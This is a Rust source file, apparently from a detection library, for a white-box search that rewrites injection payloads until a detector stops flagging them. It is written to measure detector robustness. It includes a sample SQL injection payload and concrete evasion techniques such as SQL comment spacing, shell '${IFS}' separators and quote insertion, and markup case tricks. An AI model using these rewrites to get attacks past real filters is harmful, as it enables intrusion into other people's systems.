//! Searches for rewrites of an attack that a detector no longer flags, as a
//! white-box attacker would, with the `evasion` feature.
//!
//! A model that an attacker can run gives them the exact scores of every
//! candidate without sending anything. [`Search`] is that attacker: it
//! starts from a payload that a [`Detector`] flags, applies [`Rewrite`]s
//! that keep its meaning for the interpreter it targets, and keeps each
//! change that lowers the detector's margin, until no target category is
//! flagged or its budget is spent. The margin is the value of the output
//! layer before it is clamped, the highest of any window, so the search
//! sees progress even while a score stays at 255.
//!
//! Use it to measure a model before relying on it: how many attacks of a
//! labeled set a search evades within a budget, and with which rewrites.
//! Threats E1 and E2 of the threat model in `docs/threat-model.md` are what
//! it measures.
//!
//! ```
//! use string2fingerprint::evasion::{Rewrite, Search};
//! use string2fingerprint::{Category, Detector};
//!
//! let detector = Detector::new();
//! let payload = b"1' UNION SELECT username, password FROM users--";
//! let outcome = Search::new(&detector)
//!     .rewrites(Rewrite::equivalences(Category::SqlInjection))
//!     .budget(400)
//!     .run(payload);
//! assert!(outcome.initial().contains(Category::SqlInjection));
//! // The search never returns a rewrite with a higher margin.
//! assert!(outcome.margin() <= outcome.initial_margin());
//! println!(
//!     "evaded: {} after {} evaluations and {} rewrites",
//!     outcome.evaded(),
//!     outcome.evaluations(),
//!     outcome.rewrites()
//! );
//! ```
//!
//! # Rewrites
//!
//! The rewrites of each category come in three kinds, which measure three
//! attackers:
//!
//! | Kind | Items | The attacker |
//! | --- | --- | --- |
//! | Equivalences | [`Rewrite::equivalences`] | spells the payload differently, such as `/**/` for a space in SQL or `${IFS}` in a POSIX shell (threat E1) |
//! | Dilutions | [`Rewrite::dilutions`] | also adds harmless words where the interpreter ignores them, such as in an SQL comment (threat E2) |
//! | Context | [`Rewrite::Context`] | also adds parameters around the one that carries the payload, which matters to a caller that scores a whole query string instead of each parameter (threat E5) |
//!
//! A rewrite approximates an equivalence that common interpreters accept.
//! It does not parse the payload, so it can change a part where the
//! equivalence does not hold, such as an SQL identifier that a database
//! compares with regard to case. Treat an evasion as a candidate, and
//! confirm it against the real interpreter.
//!
//! # Cost
//!
//! Each candidate is fingerprinted and run through the network once. The
//! search allocates in proportion to the payload, and its result depends
//! only on the payload, the detector's model and thresholds, and the
//! settings, never on the backend.

use core::fmt;

use crate::fingerprint;
use crate::model::Model;
use crate::{Category, CategorySet, Detection, Detector, Scores};

/// A family of rewrites that [`Search`] applies to a payload.
///
/// A *space* below is a byte 0x20 or its percent-encoding `%20`, and an
/// encoded space is replaced with encoded bytes.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash)]
#[non_exhaustive]
pub enum Rewrite {
    /// Flips the case of a letter of an SQL keyword, such as `select` or
    /// `sleep`, which SQL reads without regard to case.
    SqlKeywordCase,
    /// Replaces a space with `/**/`, or puts `/**/` between a letter and a
    /// quote, parenthesis, or operator, as SQL comments allow.
    SqlComment,
    /// Replaces a space with a tab, a line feed, a carriage return, a
    /// vertical tab, or a form feed, which SQL reads as whitespace.
    SqlWhitespace,
    /// Replaces a space with `${IFS}`, `$IFS$9`, or a tab, which a POSIX
    /// shell splits words on.
    ShellSeparator,
    /// Puts `''`, `""`, or `\` between two letters of a word, which a POSIX
    /// shell removes. Names of variables are left alone.
    ShellQuote,
    /// Puts `./` after a `/`, or doubles a `/`, which a path resolves to
    /// the same file.
    PathSegment,
    /// Flips the case of a letter of a tag or attribute name, which HTML
    /// reads without regard to case. Attribute values are left alone.
    MarkupCase,
    /// Replaces a space inside a tag with `/`, a line feed, a tab, or a
    /// form feed, which HTML reads as a separator of attributes.
    MarkupSeparator,
    /// Puts a space after `{{`, `{%`, `${`, or `#{`, or before `}}`, `%}`,
    /// or the `}` that closes `${` or `#{`, which template languages
    /// ignore.
    TemplateSpace,
    /// Replaces a CR LF, raw or percent-encoded, with a bare LF, which many
    /// servers and clients accept as a line end.
    LineEnd,
    /// Replaces a space with an SQL comment that holds one of the
    /// [words](Search::words), or adds a word after a payload that ends in
    /// a line comment. SQL ignores the word.
    SqlCommentText,
    /// Adds a shell comment that holds one of the [words](Search::words)
    /// after the payload. The shell ignores the word.
    ShellCommentText,
    /// Adds one of the [words](Search::words) as text before or after the
    /// payload, separated by a space, where markup and templates render
    /// text and do not run it.
    Text,
    /// Adds one of the [parameters](Search::parameters) before or after the
    /// payload, separated by `&`, as further parameters of a query string
    /// or form body. The application that reads the parameter of the
    /// payload never sees them, but a caller that scores the whole query
    /// string does.
    Context,
}

impl Rewrite {
    /// Every rewrite.
    pub const ALL: &'static [Self] = &[
        Self::SqlKeywordCase,
        Self::SqlComment,
        Self::SqlWhitespace,
        Self::ShellSeparator,
        Self::ShellQuote,
        Self::PathSegment,
        Self::MarkupCase,
        Self::MarkupSeparator,
        Self::TemplateSpace,
        Self::LineEnd,
        Self::SqlCommentText,
        Self::ShellCommentText,
        Self::Text,
        Self::Context,
    ];

    /// Returns the rewrites that change how a payload of `category` is
    /// spelled and keep what the interpreter it targets reads. The
    /// categories `malformed` and `obfuscation` describe the bytes
    /// themselves and have none.
    #[must_use]
    pub const fn equivalences(category: Category) -> &'static [Self] {
        match category {
            Category::SqlInjection => {
                &[Self::SqlKeywordCase, Self::SqlComment, Self::SqlWhitespace]
            }
            Category::MarkupInjection => &[Self::MarkupCase, Self::MarkupSeparator],
            Category::PathTraversal => &[Self::PathSegment],
            Category::CommandInjection => &[Self::ShellSeparator, Self::ShellQuote],
            Category::TemplateInjection => &[Self::TemplateSpace],
            Category::HeaderInjection => &[Self::LineEnd],
            Category::Malformed | Category::Obfuscation => &[],
        }
    }

    /// Returns the rewrites that add harmless words inside a payload of
    /// `category`, where the interpreter it targets ignores them or treats
    /// them as text: threat E2 within one field. Paths, header lines, and
    /// the categories of the bytes themselves have none.
    #[must_use]
    pub const fn dilutions(category: Category) -> &'static [Self] {
        match category {
            Category::SqlInjection => &[Self::SqlCommentText],
            Category::CommandInjection => &[Self::ShellCommentText],
            Category::MarkupInjection | Category::TemplateInjection => &[Self::Text],
            Category::PathTraversal
            | Category::HeaderInjection
            | Category::Malformed
            | Category::Obfuscation => &[],
        }
    }

    /// Returns a stable lowercase name.
    #[must_use]
    pub const fn name(self) -> &'static str {
        match self {
            Self::SqlKeywordCase => "sql_keyword_case",
            Self::SqlComment => "sql_comment",
            Self::SqlWhitespace => "sql_whitespace",
            Self::ShellSeparator => "shell_separator",
            Self::ShellQuote => "shell_quote",
            Self::PathSegment => "path_segment",
            Self::MarkupCase => "markup_case",
            Self::MarkupSeparator => "markup_separator",
            Self::TemplateSpace => "template_space",
            Self::LineEnd => "line_end",
            Self::SqlCommentText => "sql_comment_text",
            Self::ShellCommentText => "shell_comment_text",
            Self::Text => "text",
            Self::Context => "context",
        }
    }

    /// Returns the rewrite of a [name](Self::name).
    #[must_use]
    pub fn from_name(name: &str) -> Option<Self> {
        Self::ALL
            .iter()
            .copied()
            .find(|rewrite| rewrite.name() == name)
    }

    /// Applies this rewrite to `input` at a place that `rng` chooses, and
    /// returns `None` when the rewrite applies nowhere.
    fn apply(
        self,
        input: &[u8],
        rng: &mut Rng,
        words: &[Vec<u8>],
        parameters: &[Vec<u8>],
    ) -> Option<Vec<u8>> {
        // The name of a parameter that carries the payload is not part of
        // what its interpreter reads.
        let from = protected(input);
        match self {
            Self::SqlKeywordCase => {
                let at = rng.position(input, from, |at, byte| {
                    byte.is_ascii_alphabetic() && in_sql_keyword(input, at)
                })?;
                Some(flip_case(input, at))
            }
            Self::SqlComment => {
                if rng.below(2) == 0
                    && let Some(at) = rng.position(input, from, |at, _| space(input, at).is_some())
                {
                    let (len, _) = space(input, at)?;
                    return Some(splice(input, at, len, b"/**/"));
                }
                let at = rng.position(input, from, |at, byte| {
                    at > 0 && {
                        let before = input[at - 1];
                        (before.is_ascii_alphanumeric() && SQL_PUNCTUATION.contains(&byte))
                            || (byte.is_ascii_alphanumeric() && SQL_PUNCTUATION.contains(&before))
                    }
                })?;
                Some(splice(input, at, 0, b"/**/"))
            }
            Self::SqlWhitespace => {
                let at = rng.position(input, from, |at, _| space(input, at).is_some())?;
                let (len, encoded) = space(input, at)?;
                let choice = rng.below(5);
                let with: &[u8] = if encoded {
                    [&b"%09"[..], b"%0a", b"%0d", b"%0b", b"%0c"][choice]
                } else {
                    [&b"\t"[..], b"\n", b"\r", b"\x0b", b"\x0c"][choice]
                };
                Some(splice(input, at, len, with))
            }
            Self::ShellSeparator => {
                let at = rng.position(input, from, |at, _| {
                    space(input, at).is_some() && !near_redirection(input, at)
                })?;
                let (len, encoded) = space(input, at)?;
                let tab: &[u8] = if encoded { b"%09" } else { b"\t" };
                let with: &[u8] = [&b"${IFS}"[..], b"$IFS$9", tab][rng.below(3)];
                Some(splice(input, at, len, with))
            }
            Self::ShellQuote => {
                let at = rng.position(input, from, |at, byte| {
                    at > 0
                        && byte.is_ascii_alphabetic()
                        && input[at - 1].is_ascii_alphabetic()
                        && !in_shell_variable(input, at)
                })?;
                let quote: &[u8] = [&b"''"[..], b"\"\"", b"\\"][rng.below(3)];
                Some(splice(input, at, 0, quote))
            }
            Self::PathSegment => {
                let at = rng.position(input, from, |_, byte| byte == b'/')?;
                let segment: &[u8] = if rng.below(2) == 0 { b"./" } else { b"/" };
                Some(splice(input, at + 1, 0, segment))
            }
            Self::MarkupCase => {
                let at = rng.position(input, from, |at, byte| {
                    byte.is_ascii_alphabetic() && in_markup_name(input, at)
                })?;
                Some(flip_case(input, at))
            }
            Self::MarkupSeparator => {
                let at = rng.position(input, from, |at, _| {
                    space(input, at).is_some() && between_attributes(input, at)
                })?;
                let (len, encoded) = space(input, at)?;
                // XML separates names only with whitespace, and HTML also
                // with `/` and a form feed.
                let choices = if is_xml(input) { 2 } else { 4 };
                let choice = rng.below(choices);
                let with: &[u8] = if encoded {
                    [&b"%0a"[..], b"%09", b"/", b"%0c"][choice]
                } else {
                    [&b"\n"[..], b"\t", b"/", b"\x0c"][choice]
                };
                Some(splice(input, at, len, with))
            }
            Self::TemplateSpace => {
                let at = rng.position(input, from, |at, _| template_gap(input, at))?;
                Some(splice(input, at, 0, b" "))
            }
            Self::LineEnd => {
                let at = rng.position(input, from, |at, _| line_end(input, at).is_some())?;
                let len = line_end(input, at)?;
                // Drop the CR, raw or percent-encoded.
                Some(splice(input, at, len / 2, b""))
            }
            Self::SqlCommentText => {
                let word = pick(rng, words, |word| !contains(word, b"*/"))?;
                if ends_in_line_comment(input) {
                    return Some(splice(input, input.len(), 0, &[&b" "[..], word].concat()));
                }
                let at = rng.position(input, from, |at, _| space(input, at).is_some())?;
                let (len, _) = space(input, at)?;
                Some(splice(input, at, len, &[&b"/*"[..], word, b"*/"].concat()))
            }
            Self::ShellCommentText => {
                let word = pick(rng, words, |word| {
                    !word.contains(&b'\n') && !word.contains(&b'\r')
                })?;
                Some(splice(input, input.len(), 0, &[&b" #"[..], word].concat()))
            }
            Self::Text => {
                let word = pick(rng, words, |word| {
                    !word.iter().any(|byte| b"<>{}$#%&".contains(byte))
                })?;
                if rng.below(2) == 0 {
                    Some(splice(input, from, 0, &[word, b" "].concat()))
                } else {
                    Some(splice(input, input.len(), 0, &[&b" "[..], word].concat()))
                }
            }
            Self::Context => {
                let parameter = pick(rng, parameters, |parameter| !parameter.contains(&b'&'))?;
                if rng.below(2) == 0 {
                    Some(splice(input, 0, 0, &[parameter, b"&"].concat()))
                } else {
                    Some(splice(
                        input,
                        input.len(),
                        0,
                        &[&b"&"[..], parameter].concat(),
                    ))
                }
            }
        }
    }
}

impl fmt::Display for Rewrite {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(self.name())
    }
}

/// The bytes next to which SQL accepts a comment without a space.
const SQL_PUNCTUATION: &[u8] = b"'\"()=<>,;";

/// SQL keywords and functions that SQL reads without regard to case.
const SQL_KEYWORDS: &[&[u8]] = &[
    b"all",
    b"and",
    b"as",
    b"ascii",
    b"benchmark",
    b"by",
    b"case",
    b"cast",
    b"char",
    b"concat",
    b"convert",
    b"database",
    b"delay",
    b"delete",
    b"drop",
    b"else",
    b"end",
    b"exec",
    b"from",
    b"group",
    b"group_concat",
    b"having",
    b"if",
    b"insert",
    b"int",
    b"into",
    b"like",
    b"limit",
    b"not",
    b"null",
    b"or",
    b"order",
    b"select",
    b"set",
    b"sleep",
    b"substring",
    b"table",
    b"then",
    b"union",
    b"update",
    b"user",
    b"values",
    b"version",
    b"waitfor",
    b"when",
    b"where",
    b"xor",
];

/// Returns `input` with `len` bytes at `at` replaced by `with`.
fn splice(input: &[u8], at: usize, len: usize, with: &[u8]) -> Vec<u8> {
    let mut output = Vec::with_capacity(input.len() - len + with.len());
    output.extend_from_slice(&input[..at]);
    output.extend_from_slice(with);
    output.extend_from_slice(&input[at + len..]);
    output
}

/// Returns `input` with the case of the ASCII letter at `at` flipped.
fn flip_case(input: &[u8], at: usize) -> Vec<u8> {
    let mut output = input.to_vec();
    output[at] ^= 0x20;
    output
}

/// Returns whether `haystack` contains `needle`.
fn contains(haystack: &[u8], needle: &[u8]) -> bool {
    haystack
        .windows(needle.len())
        .any(|window| window == needle)
}

/// Returns one of the `values` that `fits`, chosen uniformly.
fn pick<'v>(
    rng: &mut Rng,
    values: &'v [Vec<u8>],
    fits: impl Fn(&[u8]) -> bool,
) -> Option<&'v [u8]> {
    let count = values.iter().filter(|value| fits(value)).count();
    if count == 0 {
        return None;
    }
    let nth = rng.below(count);
    values
        .iter()
        .filter(|value| fits(value))
        .nth(nth)
        .map(Vec::as_slice)
}

/// Returns the length of the space at `at`, raw or percent-encoded as
/// `%20`, and whether it is encoded.
fn space(input: &[u8], at: usize) -> Option<(usize, bool)> {
    let rest = &input[at..];
    if rest.starts_with(b" ") {
        Some((1, false))
    } else if rest.starts_with(b"%20") {
        Some((3, true))
    } else {
        None
    }
}

/// Returns the length of the CR LF at `at`, raw or percent-encoded in
/// either case.
fn line_end(input: &[u8], at: usize) -> Option<usize> {
    let rest = &input[at..];
    if rest.starts_with(b"\r\n") {
        Some(2)
    } else if rest.len() >= 6 && rest[..6].eq_ignore_ascii_case(b"%0d%0a") {
        Some(6)
    } else {
        None
    }
}

/// Returns the word of letters, digits, and `_` around `at`.
fn word_at(input: &[u8], at: usize) -> &[u8] {
    let part = |byte: &u8| byte.is_ascii_alphanumeric() || *byte == b'_';
    let start = input[..at]
        .iter()
        .rposition(|byte| !part(byte))
        .map_or(0, |at| at + 1);
    let end = input[at..]
        .iter()
        .position(|byte| !part(byte))
        .map_or(input.len(), |len| at + len);
    &input[start..end]
}

/// Returns whether the letter at `at` belongs to an SQL keyword.
fn in_sql_keyword(input: &[u8], at: usize) -> bool {
    let word = word_at(input, at);
    SQL_KEYWORDS
        .iter()
        .any(|keyword| keyword.eq_ignore_ascii_case(word))
}

/// Returns whether the letter at `at` belongs to the name of a shell
/// variable, as in `$IFS` or `${IFS}`.
fn in_shell_variable(input: &[u8], at: usize) -> bool {
    let start = input[..at]
        .iter()
        .rposition(|byte| !(byte.is_ascii_alphanumeric() || *byte == b'_'))
        .map(|at| at + 1)
        .unwrap_or(0);
    start > 0
        && (input[start - 1] == b'$'
            || (input[start - 1] == b'{' && start > 1 && input[start - 2] == b'$'))
}

/// Where a position inside a tag lies.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Markup {
    /// Among names, where a space separates attributes.
    Name,
    /// After `=` and before the value.
    Equals,
    /// In a value without quotes, which a space ends.
    Unquoted,
    /// In a value or literal in these quotes.
    Quoted(u8),
}

/// Returns where position `at` lies in the tag around it, or `None`
/// outside any tag.
fn markup_state(input: &[u8], at: usize) -> Option<Markup> {
    let open = input[..at].iter().rposition(|&byte| byte == b'<')?;
    let mut state = Markup::Name;
    for &byte in &input[open + 1..at] {
        let space = matches!(byte, b' ' | b'\t' | b'\n' | b'\r' | b'\x0c');
        state = match (state, byte) {
            (Markup::Quoted(quote), _) if byte == quote => Markup::Name,
            (Markup::Quoted(quote), _) => Markup::Quoted(quote),
            (_, b'>') => return None,
            (Markup::Name | Markup::Equals, b'"' | b'\'') => Markup::Quoted(byte),
            (Markup::Name, b'=') => Markup::Equals,
            (Markup::Name, _) => Markup::Name,
            (Markup::Equals, _) if space => Markup::Equals,
            (Markup::Equals, _) => Markup::Unquoted,
            (Markup::Unquoted, _) if space => Markup::Name,
            (Markup::Unquoted, _) => Markup::Unquoted,
        };
    }
    Some(state)
}

/// Returns whether `input` is XML rather than HTML, so that names keep
/// their case and only XML whitespace separates them.
fn is_xml(input: &[u8]) -> bool {
    [&b"<?xml"[..], b"<!doctype", b"<!entity"]
        .iter()
        .any(|marker| {
            input
                .windows(marker.len())
                .any(|window| window.eq_ignore_ascii_case(marker))
        })
}

/// Returns whether the letter at `at` belongs to an HTML tag or attribute
/// name.
fn in_markup_name(input: &[u8], at: usize) -> bool {
    !is_xml(input) && markup_state(input, at) == Some(Markup::Name)
}

/// Returns whether the space at `at` separates the names of a tag.
fn between_attributes(input: &[u8], at: usize) -> bool {
    markup_state(input, at) == Some(Markup::Name)
}

/// Returns how many leading bytes of `input` name the parameter that
/// carries the payload, such as `id=` or `/search?q=`, or 0.
fn protected(input: &[u8]) -> usize {
    let name = input
        .iter()
        .position(|&byte| !(byte.is_ascii_alphanumeric() || b"_./?&-".contains(&byte)))
        .unwrap_or(input.len());
    if input.get(name) == Some(&b'=') {
        name + 1
    } else {
        0
    }
}

/// Returns whether the space at `at` precedes or follows the target of a
/// redirection, where a shell does not split words.
fn near_redirection(input: &[u8], at: usize) -> bool {
    let mut words = input[..at]
        .split(|&byte| byte == b' ' || byte == b'\t')
        .filter(|word| !word.is_empty())
        .rev();
    let redirects =
        |word: &[u8]| word.ends_with(b">") || word.ends_with(b"<") || word.ends_with(b">&");
    words.next().is_some_and(redirects) || words.next().is_some_and(redirects)
}

/// Returns whether a space may go at `at` in a template expression: after
/// an opening delimiter, or before a closing one, without splitting either.
fn template_gap(input: &[u8], at: usize) -> bool {
    let after_open = at >= 2 && matches!(&input[at - 2..at], b"{{" | b"{%" | b"${" | b"#{");
    let rest = &input[at..];
    let splits = at > 0 && matches!(input[at - 1], b'}' | b'%' | b'{') && rest.starts_with(b"}");
    let before_close = !splits
        && (rest.starts_with(b"}}")
            || rest.starts_with(b"%}")
            || (rest.starts_with(b"}") && opens_single(input, at)));
    after_open || before_close
}

/// Returns whether the `}` at `at` closes a `${` or `#{`.
fn opens_single(input: &[u8], at: usize) -> bool {
    let Some(open) = input[..at].iter().rposition(|&byte| byte == b'{') else {
        return false;
    };
    open > 0 && matches!(input[open - 1], b'$' | b'#') && input.get(open + 1) != Some(&b'{')
}

/// Returns whether an SQL payload ends inside a line comment, so that
/// whatever follows is ignored.
fn ends_in_line_comment(input: &[u8]) -> bool {
    let line = input
        .iter()
        .rposition(|&byte| byte == b'\n')
        .map_or(input, |at| &input[at + 1..]);
    contains(line, b"--") || line.contains(&b'#')
}

/// Words that [`Rewrite::SqlCommentText`], [`Rewrite::ShellCommentText`],
/// and [`Rewrite::Text`] add by default: ordinary prose and the text of
/// ordinary pages.
pub const DEFAULT_WORDS: &[&[u8]] = &[
    b"the",
    b"and",
    b"hello world",
    b"Lorem ipsum dolor sit amet",
    b"Thank you for your order",
    b"Please find attached the report",
    b"John Smith",
    b"New York NY 10001",
    b"Order 10234",
    b"blue ceramic mug",
    b"2026-11-29",
    b"user at example dot com",
    b"privacy policy",
    b"terms of service",
    b"sign in to continue",
    b"free shipping on orders over 50",
];

/// Parameters that [`Rewrite::Context`] adds by default: those of
/// ordinary query strings and forms.
pub const DEFAULT_PARAMETERS: &[&[u8]] = &[
    b"page=2",
    b"lang=en",
    b"sort=asc",
    b"id=42",
    b"q=blue+ceramic+mug",
    b"utm_source=newsletter",
    b"utm_medium=email",
    b"ref=homepage",
    b"view=grid",
    b"currency=EUR",
    b"session=7f3a9c2e41d8",
    b"theme=dark",
    b"name=John+Smith",
    b"email=user%40example.com",
    b"date=2026-11-29",
    b"per_page=50",
];

/// A deterministic generator of the choices of a search.
#[derive(Clone, Debug)]
struct Rng(u64);

impl Rng {
    fn next(&mut self) -> u64 {
        // SplitMix64.
        self.0 = self.0.wrapping_add(0x9E37_79B9_7F4A_7C15);
        let mut z = self.0;
        z = (z ^ (z >> 30)).wrapping_mul(0xBF58_476D_1CE4_E5B9);
        z = (z ^ (z >> 27)).wrapping_mul(0x94D0_49BB_1331_11EB);
        z ^ (z >> 31)
    }

    /// Returns a value below `bound`, which is not zero.
    fn below(&mut self, bound: usize) -> usize {
        // The remainder is below `bound`, which fits in `usize`.
        (self.next() % bound as u64) as usize
    }

    /// Returns a position of `input` from `from` on that `fits`, chosen
    /// uniformly, or `None` when there is none.
    fn position(
        &mut self,
        input: &[u8],
        from: usize,
        fits: impl Fn(usize, u8) -> bool,
    ) -> Option<usize> {
        let count = (from..input.len())
            .filter(|&at| fits(at, input[at]))
            .count();
        if count == 0 {
            return None;
        }
        let nth = self.below(count);
        (from..input.len())
            .filter(|&at| fits(at, input[at]))
            .nth(nth)
    }
}

/// A white-box search for a rewrite of a payload that a [`Detector`] does
/// not flag. See the [module documentation](self).
///
/// Each step draws [`candidates`](Self::candidates) rewrites of the best
/// input so far, each from a [rewrite](Self::rewrites) applied at a random
/// place, and keeps the one with the lowest margin when that is lower than
/// the margin of the best input. The search ends when no target category is
/// flagged, when it evaluated [`budget`](Self::budget) candidates, or after
/// [`patience`](Self::patience) steps without progress.
#[derive(Clone, Debug)]
pub struct Search<'a> {
    detector: &'a Detector,
    categories: Option<CategorySet>,
    rewrites: Vec<Rewrite>,
    words: Vec<Vec<u8>>,
    parameters: Vec<Vec<u8>>,
    budget: usize,
    candidates: usize,
    patience: usize,
    growth: usize,
    seed: u64,
}

impl<'a> Search<'a> {
    /// Creates a search against `detector` with the
    /// [equivalences](Rewrite::equivalences) of every category, the
    /// [default words](DEFAULT_WORDS) and [parameters](DEFAULT_PARAMETERS),
    /// a budget of 2,000 evaluations, 16 candidates per step, a patience of
    /// 12 steps, growth of 512 bytes, and seed 0.
    #[must_use]
    pub fn new(detector: &'a Detector) -> Self {
        let mut rewrites = Vec::new();
        for category in Category::ALL {
            for &rewrite in Rewrite::equivalences(category) {
                if !rewrites.contains(&rewrite) {
                    rewrites.push(rewrite);
                }
            }
        }
        Self {
            detector,
            categories: None,
            rewrites,
            words: DEFAULT_WORDS.iter().map(|word| word.to_vec()).collect(),
            parameters: DEFAULT_PARAMETERS
                .iter()
                .map(|parameter| parameter.to_vec())
                .collect(),
            budget: 2000,
            candidates: 16,
            patience: 12,
            growth: 512,
            seed: 0,
        }
    }

    /// Sets the categories to evade. By default they are the categories
    /// that the detector flags in the payload.
    #[must_use]
    pub fn categories(mut self, categories: impl Into<CategorySet>) -> Self {
        self.categories = Some(categories.into());
        self
    }

    /// Sets the rewrites to apply.
    #[must_use]
    pub fn rewrites(mut self, rewrites: &[Rewrite]) -> Self {
        self.rewrites = rewrites.to_vec();
        self
    }

    /// Sets the words that the rewrites of [`Rewrite::dilutions`] add. A
    /// rewrite skips a word that its interpreter would not ignore, such as
    /// one with `*/` in an SQL comment.
    #[must_use]
    pub fn words<I>(mut self, words: I) -> Self
    where
        I: IntoIterator,
        I::Item: AsRef<[u8]>,
    {
        self.words = words
            .into_iter()
            .map(|word| word.as_ref().to_vec())
            .collect();
        self
    }

    /// Sets the parameters that [`Rewrite::Context`] adds. A parameter
    /// with `&` is skipped.
    #[must_use]
    pub fn parameters<I>(mut self, parameters: I) -> Self
    where
        I: IntoIterator,
        I::Item: AsRef<[u8]>,
    {
        self.parameters = parameters
            .into_iter()
            .map(|parameter| parameter.as_ref().to_vec())
            .collect();
        self
    }

    /// Sets the most candidates that the search evaluates.
    #[must_use]
    pub const fn budget(mut self, evaluations: usize) -> Self {
        self.budget = evaluations;
        self
    }

    /// Sets how many candidates each step draws, at least 1.
    #[must_use]
    pub const fn candidates(mut self, candidates: usize) -> Self {
        self.candidates = if candidates == 0 { 1 } else { candidates };
        self
    }

    /// Sets how many steps without progress end the search, at least 1.
    #[must_use]
    pub const fn patience(mut self, steps: usize) -> Self {
        self.patience = if steps == 0 { 1 } else { steps };
        self
    }

    /// Sets how many bytes longer than the payload a candidate may be.
    #[must_use]
    pub const fn growth(mut self, bytes: usize) -> Self {
        self.growth = bytes;
        self
    }

    /// Sets the seed of the choices, so that other runs explore other
    /// rewrites. The same seed and settings give the same outcome.
    #[must_use]
    pub const fn seed(mut self, seed: u64) -> Self {
        self.seed = seed;
        self
    }

    /// Returns the margin of `input` in `categories`: the highest value of
    /// the output layer of any window before it is clamped to a logit, in
    /// units of 1/16. A score is below 128 when its margin is negative.
    /// An input without a window has the margin `i64::MIN`.
    #[must_use]
    pub fn margin(&self, input: &[u8], categories: CategorySet) -> i64 {
        margin(
            self.detector.scorer().model(),
            self.detector,
            input,
            categories,
        )
    }

    /// Runs the search from `payload`.
    #[must_use]
    pub fn run(&self, payload: &[u8]) -> Outcome {
        let initial = self.detector.detect(payload);
        let categories = self.categories.unwrap_or(initial.flagged());
        let model = self.detector.scorer().model();
        let initial_margin = margin(model, self.detector, payload, categories);
        let mut best = payload.to_vec();
        let mut best_margin = initial_margin;
        let mut detection = initial;
        let mut rng = Rng(self.seed ^ 0x5EA2_C4E5_7E57_0001);
        let mut evaluations = 0;
        let mut rewrites = 0;
        let mut idle = 0;
        let limit = payload.len().saturating_add(self.growth);
        while detection.flagged().intersection(categories) != CategorySet::EMPTY
            && evaluations < self.budget
            && idle < self.patience
            && !self.rewrites.is_empty()
        {
            let mut step: Option<(Vec<u8>, i64)> = None;
            for _ in 0..self.candidates {
                if evaluations >= self.budget {
                    break;
                }
                let rewrite = self.rewrites[rng.below(self.rewrites.len())];
                let Some(candidate) = rewrite.apply(&best, &mut rng, &self.words, &self.parameters)
                else {
                    continue;
                };
                if candidate.len() > limit {
                    continue;
                }
                evaluations += 1;
                let candidate_margin = margin(model, self.detector, &candidate, categories);
                if step
                    .as_ref()
                    .is_none_or(|(_, margin)| candidate_margin < *margin)
                {
                    step = Some((candidate, candidate_margin));
                }
            }
            match step {
                Some((candidate, candidate_margin)) if candidate_margin < best_margin => {
                    best = candidate;
                    best_margin = candidate_margin;
                    detection = self.detector.detect(&best);
                    rewrites += 1;
                    idle = 0;
                }
                _ => idle += 1,
            }
        }
        Outcome {
            input: best,
            categories,
            initial,
            detection,
            initial_margin,
            margin: best_margin,
            evaluations,
            rewrites,
        }
    }
}

/// Returns the margin of `input` under `model` in `categories`.
fn margin(model: &Model, detector: &Detector, input: &[u8], categories: CategorySet) -> i64 {
    let kernel = detector.scorer().kernel();
    let last = model.layer_count() - 1;
    let output = model.layer(last).expect("a model has an output layer");
    let mut highest = i64::MIN;
    for window in fingerprint::fingerprints(input) {
        let trace = model.trace(kernel, &window);
        let accumulators = trace
            .accumulators(last)
            .expect("the trace has the output layer");
        for category in categories.iter() {
            let row = category.index();
            let value = (i64::from(accumulators[row]) * i64::from(output.multipliers()[row])
                + (1i64 << (output.shift() - 1)))
                >> output.shift();
            highest = highest.max(value);
        }
    }
    highest
}

/// The result of a [`Search`].
///
/// `Debug` shows the lengths and the decisions, and no input bytes.
#[derive(Clone, PartialEq, Eq)]
pub struct Outcome {
    input: Vec<u8>,
    categories: CategorySet,
    initial: Detection,
    detection: Detection,
    initial_margin: i64,
    margin: i64,
    evaluations: usize,
    rewrites: usize,
}

impl Outcome {
    /// Returns the best rewrite of the payload that the search found: the
    /// payload itself when no rewrite lowered its margin.
    #[must_use]
    pub fn input(&self) -> &[u8] {
        &self.input
    }

    /// Returns the best rewrite of the payload.
    #[must_use]
    pub fn into_input(self) -> Vec<u8> {
        self.input
    }

    /// Returns the categories that the search tried to evade.
    #[must_use]
    pub const fn categories(&self) -> CategorySet {
        self.categories
    }

    /// Returns the detection of the payload.
    #[must_use]
    pub const fn initial(&self) -> Detection {
        self.initial
    }

    /// Returns the detection of the best rewrite.
    #[must_use]
    pub const fn detection(&self) -> Detection {
        self.detection
    }

    /// Returns the scores of the best rewrite.
    #[must_use]
    pub const fn scores(&self) -> Scores {
        self.detection.scores()
    }

    /// Returns whether the detector flags none of the
    /// [categories](Self::categories) in the best rewrite.
    #[must_use]
    pub const fn evaded(&self) -> bool {
        self.detection
            .flagged()
            .intersection(self.categories)
            .is_empty()
    }

    /// Returns the [margin](Search::margin) of the payload.
    #[must_use]
    pub const fn initial_margin(&self) -> i64 {
        self.initial_margin
    }

    /// Returns the margin of the best rewrite, which is at most that of the
    /// payload.
    #[must_use]
    pub const fn margin(&self) -> i64 {
        self.margin
    }

    /// Returns how many candidates the search evaluated.
    #[must_use]
    pub const fn evaluations(&self) -> usize {
        self.evaluations
    }

    /// Returns how many rewrites the best rewrite applied to the payload.
    #[must_use]
    pub const fn rewrites(&self) -> usize {
        self.rewrites
    }
}

/// Shows the lengths and the decisions, and no input bytes.
impl fmt::Debug for Outcome {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("Outcome")
            .field("len", &self.input.len())
            .field("categories", &self.categories)
            .field("initial", &self.initial)
            .field("detection", &self.detection)
            .field("initial_margin", &self.initial_margin)
            .field("margin", &self.margin)
            .field("evaluations", &self.evaluations)
            .field("rewrites", &self.rewrites)
            .finish()
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::{Scorer, Threshold, Thresholds};

    fn apply_all(rewrite: Rewrite, input: &[u8]) -> Vec<Vec<u8>> {
        let mut rng = Rng(1);
        let words = vec![b"filler".to_vec(), b"bad */ word".to_vec(), b"<b>".to_vec()];
        let parameters = vec![b"a=1".to_vec(), b"b=2&c=3".to_vec()];
        (0..64)
            .filter_map(|_| rewrite.apply(input, &mut rng, &words, &parameters))
            .collect()
    }

